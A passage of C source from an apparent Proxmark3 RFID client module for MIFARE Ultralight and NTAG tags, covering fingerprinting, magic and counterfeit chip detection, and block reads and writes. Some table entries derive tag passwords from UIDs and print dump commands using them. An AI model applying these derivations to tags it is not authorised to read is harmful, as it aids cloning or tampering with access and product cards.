            is_generation = resp.data.asDwords[0] & 0xFFFF;
        }
    }

    if ((is_generation & MAGIC_FLAG_GEN_1A) == MAGIC_FLAG_GEN_1A) {
        return MFU_TT_MAGIC_1A | MFU_TT_MAGIC;
    }

    if ((is_generation & MAGIC_FLAG_GEN_1B) == MAGIC_FLAG_GEN_1B) {
        return MFU_TT_MAGIC_1B | MFU_TT_MAGIC;
    }

    if ((is_generation & MAGIC_FLAG_NTAG21X) == MAGIC_FLAG_NTAG21X) {
        return MFU_TT_MAGIC_NTAG21X | MFU_TT_MAGIC;
    }

    return MFU_TT_UNKNOWN;
}

static char *mfu_generate_filename(const char *prefix, const char *suffix) {
    iso14a_card_select_t card;
    if (ul_select(&card) == false) {
        PrintAndLogEx(WARNING, "No tag found.");
        return NULL;
    }

    char *fptr = calloc(sizeof(char) * (strlen(prefix) + strlen(suffix)) + sizeof(card.uid) * 2 + 1,  sizeof(uint8_t));
    if (fptr == NULL) {
        PrintAndLogEx(WARNING, "Failed to allocate memory");
        return NULL;
    }
    strcpy(fptr, prefix);
    FillFileNameByUID(fptr, card.uid, suffix, card.uidlen);
    return fptr;
}

// used with the Amiibo dumps loading...
// Not related to 'hf mfu dump'
static int mfu_dump_tag(uint16_t pages, void **pdata, uint16_t *len, bool use_schann) {

    // read uid
    iso14a_card_select_t card;
    if (ul_select(&card) == false) {
        return PM3_ECARDEXCHANGE;
    }

    int res = PM3_SUCCESS;
    uint16_t maxbytes = (pages * MFU_BLOCK_SIZE);

    *pdata = calloc(maxbytes, sizeof(uint8_t));
    if (*pdata == NULL) {
        PrintAndLogEx(WARNING, "Failed to allocate memory");
        res = PM3_EMALLOC;
        goto out;
    }

    // read card
    mful_readblock_t packet = {
        .block_no = 0,
        .num_of_blocks = 4,
        .keytype = 2,                // UL_EV1/NTAG auth
        .keylen = 4,
        .use_schann = use_schann,
    };

    // generate PWD
    num_to_bytes(ul_ev1_pwdgenB(card.uid), 4, packet.key);

    clearCommandBuffer();
    SendCommandNG(CMD_HF_MIFAREU_READCARD, (uint8_t *)&packet, sizeof(packet));
    PacketResponseNG resp;
    if (WaitForResponseTimeout(CMD_HF_MIFAREU_READCARD, &resp, 2500) == false) {
        PrintAndLogEx(WARNING, "command execution time out");
        free(*pdata);
        *pdata = NULL;
        res = PM3_ETIMEOUT;
        goto out;
    }

    if (resp.status != PM3_SUCCESS) {
        PrintAndLogEx(WARNING, "Failed reading card");
        free(*pdata);
        *pdata = NULL;
        res = resp.status;
        goto out;
    }

    // read all memory
    mful_readblock_resp_t *payload = (mful_readblock_resp_t *)resp.data.asBytes;
    uint32_t startindex = payload->startidx;
    uint32_t buffer_size = payload->bytelen;

    if (buffer_size > maxbytes) {
        PrintAndLogEx(FAILED, "Data exceeded buffer size!");
        buffer_size = maxbytes;
    }

    if (GetFromDevice(BIG_BUF, *pdata, buffer_size, startindex, NULL, 0, NULL, 2500, false) == false) {
        PrintAndLogEx(WARNING, "command execution time out");
        free(*pdata);
        *pdata = NULL;
        res = PM3_ETIMEOUT;
        goto out;
    }

    if (len) {
        *len = buffer_size;
    }

out:
    return res;
}

/*
Lego Dimensions,
  Version: 00 04 04 02 01 00 0F 03

  matching bytes:
  index 12  ( 3 * 4 )
   E1 10 12 00 01 03 A0 0C 34 03 13 D1 01 0F 54 02 65 6E
*/

typedef struct {
    const char *desc;
    uint8_t mpos;
    uint8_t mlen;
    const char *match;
    uint32_t (*otp)(const uint8_t *uid);
    const char *hint;
} mfu_otp_identify_t;

static mfu_otp_identify_t mfu_otp_ident_table[] = {
    { "SALTO Systems card", 12, 4, "534C544F", ul_c_otpgenA, NULL },
    { NULL, 0, 0, NULL, NULL, NULL}   // must be the last item
};

static mfu_otp_identify_t *mfu_match_otp_fingerprint(uint8_t *uid, uint8_t *data) {
    uint8_t i = 0;
    do {
        if (mfu_otp_ident_table[i].desc == NULL) {
            break;
        }
        int ml = 0;
        uint8_t mtmp[40] = {0};

        // static or dynamic created OTP to fingerprint.
        if (mfu_otp_ident_table[i].match) {
            param_gethex_to_eol(mfu_otp_ident_table[i].match, 0, mtmp, sizeof(mtmp), &ml);
        } else {
            uint32_t otp = mfu_otp_ident_table[i].otp(uid);
            num_to_bytes(otp, 4, mtmp);
        }

        int min = MIN(mfu_otp_ident_table[i].mlen, 4);

        PrintAndLogEx(DEBUG, "uid.... %s", sprint_hex_inrow(uid, 7));
        PrintAndLogEx(DEBUG, "calc... %s", sprint_hex_inrow(mtmp, 4));
        PrintAndLogEx(DEBUG, "dump... %s", sprint_hex_inrow(data + mfu_otp_ident_table[i].mpos, min));

        bool m2 = (memcmp(mtmp, data + mfu_otp_ident_table[i].mpos, min) == 0);
        if (m2) {
            PrintAndLogEx(DEBUG, "( fingerprint ) found %s", mfu_otp_ident_table[i].desc);
            return &mfu_otp_ident_table[i];
        }
    } while (++i < ARRAYLEN(mfu_otp_ident_table));
    return NULL;
}

typedef struct {
    const char *desc;
    const char *version;
    uint8_t mpos;
    uint8_t mlen;
    const char *match;
    uint32_t (*Pwd)(const uint8_t *uid);
    uint16_t (*Pack)(const uint8_t *uid);
    const char *hint;
} mfu_identify_t;

static mfu_identify_t mfu_ident_table[] = {
    {
        "Jooki", "0004040201000F03",
        12, 32, "E11012000103A00C340329D101255504732E6A6F6F6B692E726F636B732F732F",
        ul_ev1_pwdgen_def, ul_ev1_packgen_def,
        "hf mfu ndefread"
    },
    {
        "Lego Dimensions", "0004040201000F03",
        12, 18, "E11012000103A00C340313D1010F5402656E",
        ul_ev1_pwdgenC, ul_ev1_packgenC,
        "hf mfu dump -k %08x"
    },
    {
        "Hotwheels", "0004040201000F03",
        9, 9, "E110120F",
        ul_ev1_pwdgen_def, ul_ev1_packgen_def,
        "hf mfu dump -k %08x"
    },
    {
        "Minecraft Earth", "0004040201000F03",
        9, 26, "48F6FFE1101200037C91012C55027069642E6D617474656C2F4167",
        ul_ev1_pwdgen_def, ul_ev1_packgen_def,
        "hf mfu dump -k %08x"
    },
    {
        "Snackworld", "0004040101000B03",
        9, 7, "483000E1100600",
        NULL, NULL,
        "hf mfu dump -k"
    },
    {
        "Amiibo", "0004040201001103",
        9, 9, "480FE0F110FFEEA500",
        ul_ev1_pwdgenB, ul_ev1_packgenB,
        "hf mfu dump -k %08x"
    },
    {
        "Amiibo - Power Up band", "0004040502021303",
        8, 10, "44000FE0F110FFEEA500",
        ul_ev1_pwdgenB, ul_ev1_packgenB,
        "hf mfu dump -k %08x"
    },
    /*
    {
        "Xiaomi AIR Purifier", "0004040201000F03",
        0, 0, "",
        ul_ev1_pwdgenE, ul_ev1_packgenE,
        "hf mfu dump -k %08x"
    },
    */
    {
        "Philips Toothbrush", "0004040201010F03",
        16, 20, "0310D1010C55027068696C6970732E636F6DFE00",
        ul_ev1_pwdgen_def, ul_ev1_packgen_def,
        "hf mfu pwdgen"
    },
    {
        "Philips Toothbrush", "0004040201010F03",
        16, 36, "0320D1011C55027068696C6970732E636F6D2F6E6663627275736868656164746170FE00",
        ul_ev1_pwdgen_def, ul_ev1_packgen_def,
        "hf mfu pwdgen"
    },
    {
        "Bank Of Archie brothers", "0004030101000B03",
        9, 11, "48F6FF0000000036343533",
        ul_ev1_pwdgen_def, ul_ev1_packgen_def,
        NULL
    },
    {
        "Art-Dass NFT card", "0004040201000F03",
        16, 16, "033ED1013A5504617274646173732E6E",
        ul_ev1_pwdgen_def, ul_ev1_packgen_def,
        NULL
    },
    {
        "Bonverde Coffe card", "0004030101000B03",
        18, 4, "644B05AA",
        ul_ev1_pwdgen_def, ul_ev1_packgen_def,
        NULL
    },
    {NULL, NULL, 0, 0, NULL, NULL, NULL, NULL}
};

static mfu_identify_t *mfu_match_fingerprint(const uint8_t *version, const uint8_t *data) {
    uint8_t i = 0;
    do {

        int vl = 0;
        uint8_t vtmp[10] = {0};
        param_gethex_to_eol(mfu_ident_table[i].version, 0, vtmp, sizeof(vtmp), &vl);

        bool m1 = (memcmp(vtmp, version, vl) == 0);
        if (m1 == false) {
            PrintAndLogEx(DEBUG, "( fingerprint ) wrong version");
            continue;
        }

        int ml = 0;
        uint8_t mtmp[40] = {0};
        param_gethex_to_eol(mfu_ident_table[i].match, 0, mtmp, sizeof(mtmp), &ml);

        bool m2 = (memcmp(mtmp, data + mfu_ident_table[i].mpos, mfu_ident_table[i].mlen) == 0);
        if (m2) {
            PrintAndLogEx(DEBUG, "( fingerprint ) found %s", mfu_ident_table[i].desc);
            return &mfu_ident_table[i];
        }
    } while (mfu_ident_table[++i].desc);
    return NULL;
}

static uint8_t mfu_max_len(void) {
    uint8_t n = 0, i = 0;
    do {
        uint8_t tmp = mfu_ident_table[i].mpos + mfu_ident_table[i].mlen;
        if (tmp > n) {
            n = tmp;
        }
    } while (mfu_ident_table[++i].desc);
    return n;
}

int mfu_get_version_uid(uint8_t *version, uint8_t *uid) {
    iso14a_card_select_t card;
    if (ul_select(&card) == false) {
        return PM3_ESOFT;
    }
    memcpy(uid, card.uid, card.uidlen);

    uint8_t v[10] = {0x00};
    int len  = ulev1_getVersion(v, sizeof(v), false);
    DropField();
    if (len != sizeof(v)) {
        return PM3_ESOFT;
    }

    memcpy(version, v, 8);
    return PM3_SUCCESS;
}

// Weak-PRNG backstop: RndB collision => counterfeit LFSR
#define MFULC_PRNG_SAMPLES 40
#define MFULC_PRNG_CLEAR   39

typedef enum {
    MFULC_PRNG_NA = 0,          // could not collect nonces
    MFULC_PRNG_WEAK,
    MFULC_PRNG_GENUINE,
    MFULC_PRNG_INCONCLUSIVE,
} mfulc_prng_t;

static mfulc_prng_t mfulc_prng_test(uint32_t samples, uint32_t *got_out, uint32_t *first_dup_out) {
    if (samples < 2) {
        samples = 2;
    }
    if (samples > 64) {
        samples = 64;
    }

    uint8_t rndb[64][8];
    uint32_t got = 0;

    // the device keeps the 8-byte ek(RndB) of each 1A 00 answer, field reset before each.
    // A batch stops at its first failed attempt, which still counts as one.
    uint8_t dummy_key[16] = {0};
    uint32_t attempts = 0;
    while (attempts < samples) {
        uint32_t want = samples - attempts;
        uint32_t n = 0;
        int res = ul3pass_authentication(dummy_key, MIFAREULC_KEY_INDEX, true, want - 1, &n, NULL, false, false, false, false, true, rndb[got], true, 0, NULL);
        if (res == PM3_ETIMEOUT) {
            break;
        }

        n = MIN(n, want);
        got += n;
        attempts += n;
        if (n < want) {
            attempts++;
        }
    }

    *got_out = got;
    *first_dup_out = 0;
    if (got < 2) {
        return MFULC_PRNG_NA;
    }

    uint32_t first_dup = 0;
    uint32_t dups = 0;
    for (uint32_t i = 0; i < got; i++) {
        for (uint32_t j = 0; j < i; j++) {
            if (memcmp(rndb[i], rndb[j], 8) == 0) {
                if (first_dup == 0) {
                    first_dup = i + 1; // 1-based draw index
                }
                dups++;
                break;
            }
        }
    }

    if (dups > 0) {
        *first_dup_out = first_dup;
        return MFULC_PRNG_WEAK;
    }
    return (got >= MFULC_PRNG_CLEAR) ? MFULC_PRNG_GENUINE : MFULC_PRNG_INCONCLUSIVE;
}

// green = counterfeit / magic, exploitable
static void mfulc_print_ic(const char *vendor, const char *ic, bool counterfeit) {
    PrintAndLogEx(SUCCESS, "Vendor....... " _YELLOW_("%s"), vendor);
    if (counterfeit) {
        PrintAndLogEx(SUCCESS, "Chip IC...... " _GREEN_("%s"), ic);
    } else {
        PrintAndLogEx(SUCCESS, "Chip IC...... " _YELLOW_("%s"), ic);
    }
}

static int mfulc_fingerprint(void) {
    iso14a_card_select_t card;
    PacketResponseNG resp;

    // Old LAB401 ULC DW
    // To be checked before FJ8010
    if (ul_select(&card) == false) {
        PrintAndLogEx(ERR, "Unable to select tag");
        DropField();
        return PM3_ESOFT;
    }
    uint8_t cmd0[] = {0xAF};
    SendIso14aReader(ISO14A_RAW | ISO14A_APPEND_CRC | ISO14A_NO_RATS, cmd0, sizeof(cmd0));
    uint16_t rlen_2017 = 0;
    if (WaitForIso14aReply(&resp, 500, &rlen_2017, NULL)) {
        if ((rlen_2017 == 11) && (resp.data.asBytes[0] == 0x00)) {
            mfulc_print_ic("Lab401", "Ultralight-C compatible, UID modifiable", true);
            DropField();
            return PM3_SUCCESS;
        }
    }
    DropField();

    // Feiju FJ8010
    if (ul_select(&card) == false) {
        PrintAndLogEx(ERR, "Unable to select tag");
        DropField();
        return PM3_ESOFT;
    }
    uint8_t cmd1[] = {0x1A, 0x2F};
    SendIso14aReader(ISO14A_RAW | ISO14A_APPEND_CRC | ISO14A_NO_RATS, cmd1, sizeof(cmd1));
    uint16_t rlen_2035 = 0;
    if (WaitForIso14aReply(&resp, 500, &rlen_2035, NULL)) {
        if ((rlen_2035 == 11) && (resp.data.asBytes[0] == 0xAF)) {
            mfulc_print_ic("Feiju", "FJ8010", true);
            DropField();
            return PM3_SUCCESS;
        }
    }
    DropField();

    // USCUID-UL with ULC authentication
    if (ul_select(&card) == false) {
        PrintAndLogEx(ERR, "Unable to select tag");
        DropField();
        return PM3_ESOFT;
    }
    uint8_t cmd2[] = {0x1A};
    SendIso14aReader(ISO14A_RAW | ISO14A_NO_RATS, cmd2, sizeof(cmd2));
    uint16_t rlen_2053 = 0;
    if (WaitForIso14aReply(&resp, 500, &rlen_2053, NULL)) {
        if ((rlen_2053 == 11) && (resp.data.asBytes[0] == 0xAF)) {
            uint8_t response[11] = {0};
            memcpy(response, resp.data.asBytes, 9);
            compute_crc(CRC_14443_A, response, 9, response + 9, response + 10);
            response[9] ^= resp.data.asBytes[9];
            response[10] ^= resp.data.asBytes[10];
            if ((response[9] == 0x6C) && (response[10] == 0xF3)) {
                mfulc_print_ic("unknown", "USCUID-UL with ULC authentication, variant 1", true);
            } else if ((response[9] == 0xB4) && (response[10] == 0xC5)) {
                mfulc_print_ic("unknown", "USCUID-UL with ULC authentication, variant 2", true);
            } else {
                mfulc_print_ic("unknown", "USCUID-UL with ULC authentication", true);
                PrintAndLogEx(INFO, "              " _RED_("unknown variant") ", please report!");
            }
            DropField();
            return PM3_SUCCESS;
        }
    }
    DropField();

    // GT23SC4489
    uint8_t cmd3a[] = {0x26};
    uint8_t cmd3b[] = {0x30};
    // 7 bit REQA, so lenbits carries it and len stays 0
    SendIso14aReaderEx(ISO14A_RAW | ISO14A_CONNECT | ISO14A_CLEARTRACE | ISO14A_NO_SELECT | ISO14A_NO_DISCONNECT
                       , cmd3a, sizeof(cmd3a), 0, 7, 0, 0);
    uint16_t rlen_2080 = 0;
    if (WaitForIso14aReply(&resp, 500, &rlen_2080, NULL)) {
        if (rlen_2080 == 2) {
            SendIso14aReader(ISO14A_RAW | ISO14A_NO_SELECT, cmd3b, sizeof(cmd3b));
            uint16_t rlen_2084 = 0;
            if (WaitForIso14aReply(&resp, 500, &rlen_2084, NULL)) {
                if (rlen_2084 == 18) {
                    mfulc_print_ic("Giantec", "GT23SC4489", true);
                    if ((resp.data.asBytes[0] != 0x04) || (resp.data.asBytes[6] != 0x15) || (resp.data.asBytes[7] != 0x89)) {
                        PrintAndLogEx(INFO, "              " _RED_("unknown variant") ", please report!");
                    }
                    DropField();
                    return PM3_SUCCESS;
                }
            }
        }
    }
    DropField();

    // Mimicking TagInfo to identify MIFARE Hospitality cards: blk2[2]=09 and blk3=E1101200
    if (ul_select(&card)) {
        uint8_t data[4] = { 0x00 };
        uint8_t cmd[] = { ISO14443A_CMD_READBLOCK, 2 };
        int status = ul_send_cmd_raw(cmd, sizeof(cmd), data, 4, false);
        if ((status > 0) && (data[2] == 0x09)) {
            cmd[1] = 3;
            status = ul_send_cmd_raw(cmd, sizeof(cmd), data, 4, false);
            if ((status > 0) && (data[0] == 0xE1) && (data[1] == 0x10) && (data[2] == 0x12) && (data[3] == 0x00)) {
                mfulc_print_ic("NXP", "MF0ICU2(H), MIFARE Hospitality", false);
                DropField();
                return PM3_SUCCESS;
            }
        }
    }
    // weak-PRNG backstop
    uint32_t got = 0, first_dup = 0;
    // green = weak / exploitable, red = genuine
    switch (mfulc_prng_test(MFULC_PRNG_SAMPLES, &got, &first_dup)) {
        case MFULC_PRNG_GENUINE:
            PrintAndLogEx(SUCCESS, "PRNG......... " _RED_("genuine"));
            mfulc_print_ic("NXP", "MF0ICU2", false);
            break;
        case MFULC_PRNG_WEAK:
            PrintAndLogEx(SUCCESS, "PRNG......... " _GREEN_("weak") " ( RndB collision at nonce %u )", first_dup);
            mfulc_print_ic("unknown", "counterfeit UL-C", true);
            break;
        case MFULC_PRNG_INCONCLUSIVE:
            PrintAndLogEx(INFO, "PRNG......... " _YELLOW_("inconclusive") " ( %u / %u nonces )", got, (uint32_t)MFULC_PRNG_CLEAR);
            mfulc_print_ic("likely NXP", "likely MF0ICU2", false);
            break;
        case MFULC_PRNG_NA:
        default:
            PrintAndLogEx(INFO, "PRNG......... n/a ( got %u nonces )", got);
            mfulc_print_ic("unknown", "unknown", false);
            break;
    }
    DropField();
    return PM3_SUCCESS;
}

static int mfu_fingerprint(uint64_t tagtype, bool has_auth_key, const uint8_t *authkey, int ak_len, bool use_schann) {

    uint8_t dbg_curr = DBG_NONE;
    uint8_t *data = NULL;
    int res = PM3_ESOFT;
    PrintAndLogEx(INFO, "");
    PrintAndLogEx(INFO, "--- " _CYAN_("Fingerprint"));

    // ULC fingerprinting
    if ((tagtype & MFU_TT_UL_C) == MFU_TT_UL_C) {
        res = mfulc_fingerprint();
    }

    uint8_t maxbytes = mfu_max_len();
    if (maxbytes == 0) {
        PrintAndLogEx(ERR, "fingerprint table wrong");
        res = PM3_ESOFT;
        goto out;
    }

    maxbytes = ((maxbytes / MFU_BLOCK_SIZE) + 1) * MFU_BLOCK_SIZE;
    maxbytes = MAX(maxbytes, TRANSIT_MFU_IDENTIFY_LEN);
    data = calloc(maxbytes, sizeof(uint8_t));
    if (data == NULL) {
        PrintAndLogEx(WARNING, "Failed to allocate memory");
        res = PM3_EMALLOC;
        goto out;
    }

    uint8_t pages = (maxbytes / MFU_BLOCK_SIZE);
    uint8_t keytype = 0;
    if (has_auth_key) {
        if ((tagtype & MFU_TT_UL_C) == MFU_TT_UL_C)
            keytype = 1; // UL_C auth
        else if ((tagtype & MFU_TT_UL_AES) == MFU_TT_UL_AES)
            keytype = 3; // UL_AES auth
        else
            keytype = 2; // UL_EV1/NTAG auth
    }

    if (getDeviceDebugLevel(&dbg_curr) != PM3_SUCCESS) {
        res = PM3_ESOFT;
        goto out;
    }

    if (setDeviceDebugLevel(DBG_NONE, false) != PM3_SUCCESS) {
        res = PM3_ESOFT;
        goto out;
    }

    // read card
    mful_readblock_t packet = {
        .block_no = 0,
        .num_of_blocks = pages,
        .keytype = keytype,
        .keylen = ak_len,
        .use_schann = use_schann,
    };
    memcpy(packet.key, authkey, ak_len);

    clearCommandBuffer();
    SendCommandNG(CMD_HF_MIFAREU_READCARD, (uint8_t *)&packet, sizeof(packet));
    PacketResponseNG resp;
    if (WaitForResponseTimeout(CMD_HF_MIFAREU_READCARD, &resp, 2500) == false) {
        PrintAndLogEx(WARNING, "command execution time out");
        res = PM3_ETIMEOUT;
        goto out;
    }

    if (resp.status != PM3_SUCCESS) {
        PrintAndLogEx(WARNING, "Failed reading card");
        res = resp.status;
        goto out;
    }

    // read all memory
    mful_readblock_resp_t *payload = (mful_readblock_resp_t *)resp.data.asBytes;
    uint32_t startindex = payload->startidx;

    uint32_t buffer_size = payload->bytelen;
    if (buffer_size > maxbytes) {
        PrintAndLogEx(FAILED, "Data exceeded buffer size!");
        buffer_size = maxbytes;
    }

    if (GetFromDevice(BIG_BUF, data, buffer_size, startindex, NULL, 0, NULL, 2500, false) == false) {
        PrintAndLogEx(WARNING, "command execution time out");
        res = PM3_ETIMEOUT;
        goto out;
    }

    uint8_t version[8] = {0};
    uint8_t uid[7] = {0};
    if (mfu_get_version_uid(version, uid) == PM3_SUCCESS) {
        mfu_identify_t *item = mfu_match_fingerprint(version, data);
        if (item) {
            PrintAndLogEx(SUCCESS, _GREEN_("%s"), item->desc);
            res = PM3_SUCCESS;

            if (item->hint) {
                if (item->Pwd) {
                    char s[40] = {0};
                    snprintf(s, sizeof(s), item->hint, item->Pwd(uid));
                    PrintAndLogEx(HINT, "Hint: Use `" _YELLOW_("%s") "`", s);
                } else {
                    PrintAndLogEx(HINT, "Hint: Use `" _YELLOW_("%s") "`", item->hint);
                }
            }
        }
    }

    // OTP checks
    mfu_otp_identify_t *item = mfu_match_otp_fingerprint(uid, data);
    if (item) {
        PrintAndLogEx(SUCCESS, _BACK_GREEN_(" %s "), item->desc);
        res = PM3_SUCCESS;

        if (item->hint) {
            if (item->otp) {
                char s[40] = {0};
                snprintf(s, sizeof(s), item->hint, item->otp(uid));
                PrintAndLogEx(HINT, "Hint: Use `" _YELLOW_("%s") "`", s);
            } else {
                PrintAndLogEx(HINT, "Hint: Use `" _YELLOW_("%s") "`", item->hint);
            }
        }
    }

    transit_idents_t transit_ids;
    if (transit_mfu_identify(data, buffer_size, &transit_ids) > 0) {
        transit_print_idents(&transit_ids);
        (void)transit_mfu_parse(data, buffer_size);
        transit_print_ident_hints(&transit_ids, NULL);
        res = PM3_SUCCESS;
    }

out:

    if (res != PM3_SUCCESS) {
        PrintAndLogEx(INFO, "n/a");
    }

    setDeviceDebugLevel(dbg_curr, false);
    free(data);
    return res;
}

static int mfu_write_block(const uint8_t *data, uint8_t datalen, uint8_t keytype, const uint8_t *auth_key_ptr, uint8_t blockno, bool use_schann) {

    mful_writeblock_t packet = {
        .block_no = blockno,
        .keytype = keytype,
        .use_schann = use_schann,
        .keylen = 0,
    };
    memcpy(packet.data, data, datalen);

    // 0 - no pwd/key, no authentication
    // 1 - 3des key (16 bytes)
    // 2 - pwd  (4 bytes)
    // 3 - AES key (16 bytes)
    if ((keytype == 1) || (keytype == 3)) {
        memcpy(packet.key, auth_key_ptr, 16);
        packet.keylen = 16;
    } else if (keytype == 2) {
        memcpy(packet.key, auth_key_ptr, 4);
        packet.keylen = 4;
    }

    clearCommandBuffer();
    PacketResponseNG resp;

    if (datalen == 16) {
        SendCommandNG(CMD_HF_MIFAREU_WRITEBL_COMPAT, (uint8_t *)&packet, sizeof(packet));
        if (WaitForResponseTimeout(CMD_HF_MIFAREU_WRITEBL_COMPAT, &resp, 1500) == false) {
            return PM3_ETIMEOUT;
        }
    } else {
        SendCommandNG(CMD_HF_MIFAREU_WRITEBL, (uint8_t *)&packet, sizeof(packet));
        if (WaitForResponseTimeout(CMD_HF_MIFAREU_WRITEBL, &resp, 1500) == false) {
            return PM3_ETIMEOUT;
        }
    }
    return resp.status;
}

// tag_version is left alone if the tag has no version bytes
// retries, when GET_VERSION gets no answer. More for writes that depend on the type
static uint64_t mfu_get_type(uint8_t *tag_version, uint8_t retries) {

    uint64_t tagtype = MFU_TT_UNKNOWN;
    iso14a_card_select_t card;

    if (ul_select(&card) == false)
        return MFU_TT_UL_ERROR;

    // Ultralight - ATQA / SAK
    if (card.atqa[1] != 0x00 || card.sak != 0x00) {
        //PrintAndLogEx(NORMAL, "Tag is not Ultralight | NTAG | MY-D |ST25TN [ATQA: %02X %02X SAK: %02X]\n", card.atqa[1], card.atqa[0], card.sak);
        DropField();
        return MFU_TT_UL_ERROR;
    }
    if ((card.uid[0] == 0x02) && (card.atqa[0] == 0x44)) {
        // ST25TN
        // read SYSBLOCK
        uint8_t data[4] = {0x00};
        int status = ul_read(0x02, data, sizeof(data), false);
        if (status <= 1) {
            tagtype = MFU_TT_UL;
        } else {
            status = ul_read(data[1] + 1, data, sizeof(data), false);
            if (status <= 1) {
                tagtype = MFU_TT_UL;
            } else {
                // data[3] == KID == 0x05 Key ID
                // data[2] == REV == 0x13 Product version
                if ((data[1] == 0x90) && (data[0] == 0x90)) {
                    tagtype = MFU_TT_ST25TN01K;
                } else if ((data[1] == 0x90) && (data[0] == 0x91)) {
                    tagtype = MFU_TT_ST25TN512;
                }
            }
        }

    } else if ((card.uid[0] == 0x05) && (card.atqa[0] == 0x44)) {
        // Infineon MY-D tests   Exam high nibble
        DropField();
        uint8_t nib = (card.uid[1] & 0xf0) >> 4;
        switch (nib) {
            // case 0: tagtype =  SLE66R35E7; break; //or SLE 66R35E7 - mifare compat... should have different sak/atqa for mf 1k
            case 1:
                tagtype =  MFU_TT_MY_D;
                break; // or SLE 66RxxS ... up to 512 pages of 8 user bytes...
            case 2:
                tagtype = MFU_TT_MY_D_NFC;
                break; // or SLE 66RxxP ... up to 512 pages of 8 user bytes... (or in nfc mode FF pages of 4 bytes)
            case 3:
                tagtype = (MFU_TT_MY_D_MOVE | MFU_TT_MY_D_MOVE_NFC);
                break; // or SLE 66R01P // 38 pages of 4 bytes //notice: we can not currently distinguish between these two
            case 7:
                tagtype =  MFU_TT_MY_D_MOVE_LEAN;
                break; // or SLE 66R01L  // 16 pages of 4 bytes
        }

    } else if ((card.uid[0] == 0x1D) && (card.atqa[0] == 0x44) && ul_fm11nt082c_check(&card)) {
        // Fudan FM11NT082C, no GET_VERSION
        tagtype = MFU_TT_FM11NT082C;
        DropField();

    } else {
        // Note that SAK might be 0x44 but also e.g. 0x04 for cards in Random ID mode
        uint8_t version[10] = {0x00};
        int len  = ulev1_getVersion(version, sizeof(version), false);
        DropField();

        // A lost answer looks like a tag without version bytes, an EV1 128 would become a NTAG203
        for (uint8_t i = 0; (i < retries) && (len < 0); i++) {
            if (ul_select(&card)) {
                len = ulev1_getVersion(version, sizeof(version), false);
                DropField();
            }
        }

        if (len == sizeof(version)) {
            memcpy(tag_version, version, 8);
        }

        switch (len) {
            case 0x0A: {
                /*
                MF0UL1001DUx 0004030100000B03
                MF0UL1101DUx 0004030101000B03
                MF0ULH1101DUx 0004030201000B03
                MF0UL1141DUF 0004030301000B03
                MF0UL2101Dxy 0004030101000E03
                MF0UL2101DUx 0004030201000E03
                MF0UL3101DUx 0004030101001103
                MF0ULH3101DUx 0004030201001103
                MF0UL5101DUx 0004030101001303
                NT2L1011F0DUx 0004040101000B03
                NT2H1011G0DUD 0004040201000B03
                NT2L1211F0DUx 0004040101000E03
                NT2H1311G0DUx 0004040201000F03
                NT2H1311F0Dxy 0004040401000F03
                NT2H1411G0DUx 0004040201011103
                NT2H1511G0DUx 0004040201001103
                NT2H1511F0Dxy 0004040401001103
                NT2H1611G0DUx 0004040201001303
                NT2H1611F0Dxy 0004040401001303
                NT2H1311C1DTL 0004040201010F03
                NT2H1311TTDUx 0004040203000F03
                NT3H1101W0FHK 0004040502001303
                NT3H1201W0FHK 0004040502001503
                NT3H1101W0FHK_Variant 0004040502011303
                NT3H1201 0004040502011503
                NT3H2111 0004040502021303
                NT3H2211 0004040502021503
                nhs 0004040600001303
                MF0UN0001DUx 0004030102000B03
                MF0UNH0001DUx 0004030202000B03
                MF0UN1001DUx 0004030103000B03
                MF0UNH1001DUx 0004030203000B03
                NT2L1001G0DUx 0004040102000B03
                NT2H1001G0DUx 0004040202000B03
                NT2H1311TTDUx 0004040203000F03
                MF0AES2001DUD 0004030104000F03 17pF
                              0004030204000F03 50pF
                              0004030304000F03 75pF

                Micron UL       0034210101000E03
                Feiju NTAG      0053040201000F03
                Feiju NTAG 215  0005340201001103
                */

                if (memcmp(version, "\x00\x04\x03\x01\x01\x00\x0B", 7) == 0)      { tagtype = MFU_TT_UL_EV1_48; break; }
                else if (memcmp(version, "\x00\x04\x03\x01\x02\x00\x0B", 7) == 0) { tagtype = MFU_TT_UL_NANO_40; break; }
                else if (memcmp(version, "\x00\x04\x03\x02\x02\x00\x0B", 7) == 0) { tagtype = MFU_TT_UL_NANO_40; break; }
                else if (memcmp(version, "\x00\x04\x03\x02\x01\x00\x0B", 7) == 0) { tagtype = MFU_TT_UL_EV1_48; break; }
                else if (memcmp(version, "\x00\x04\x03\x01\x01\x00\x0E", 7) == 0) { tagtype = MFU_TT_UL_EV1_128; break; }
                else if (memcmp(version, "\x00\x04\x03\x02\x01\x00\x0E", 7) == 0) { tagtype = MFU_TT_UL_EV1_128; break; }
                else if (memcmp(version, "\x00\x04\x03\x01\x04\x00\x0F\x03", 8) == 0) { tagtype = MFU_TT_UL_AES; break; }
                else if (memcmp(version, "\x00\x04\x03\x02\x04\x00\x0F\x03", 8) == 0) { tagtype = MFU_TT_UL_AES; break; }
                else if (memcmp(version, "\x00\x04\x03\x03\x04\x00\x0F\x03", 8) == 0) { tagtype = MFU_TT_UL_AES; break; }
                else if (memcmp(version, "\x00\x34\x21\x01\x01\x00\x0E", 7) == 0) { tagtype = MFU_TT_UL_EV1_128; break; } // Mikron JSC Russia EV1 41 pages tag
                else if (memcmp(version, "\x00\x04\x04\x01\x01\x00\x0B", 7) == 0) { tagtype = MFU_TT_NTAG_210; break; }
                else if (memcmp(version, "\x00\x04\x04\x01\x02\x00\x0B", 7) == 0) { tagtype = MFU_TT_NTAG_210u; break; }
                else if (memcmp(version, "\x00\x04\x04\x02\x02\x00\x0B", 7) == 0) { tagtype = MFU_TT_NTAG_210u; break; }
                else if (memcmp(version, "\x00\x04\x04\x01\x01\x00\x0E", 7) == 0) { tagtype = MFU_TT_NTAG_212; break; }
                else if (memcmp(version, "\x00\x04\x04\x02\x01\x00\x0F", 7) == 0) { tagtype = MFU_TT_NTAG_213; break; }
                else if (memcmp(version, "\x00\x53\x04\x02\x01\x00\x0F", 7) == 0) { tagtype = MFU_TT_NTAG_213; break; } // Shanghai Feiju Microelectronics Co. Ltd. China (Xiaomi Air Purifier filter)
                else if (memcmp(version, "\x00\x04\x04\x02\x01\x01\x0F", 7) == 0) { tagtype = MFU_TT_NTAG_213_C; break; }
                else if (memcmp(version, "\x00\x04\x04\x02\x01\x00\x11", 7) == 0) { tagtype = MFU_TT_NTAG_215; break; }
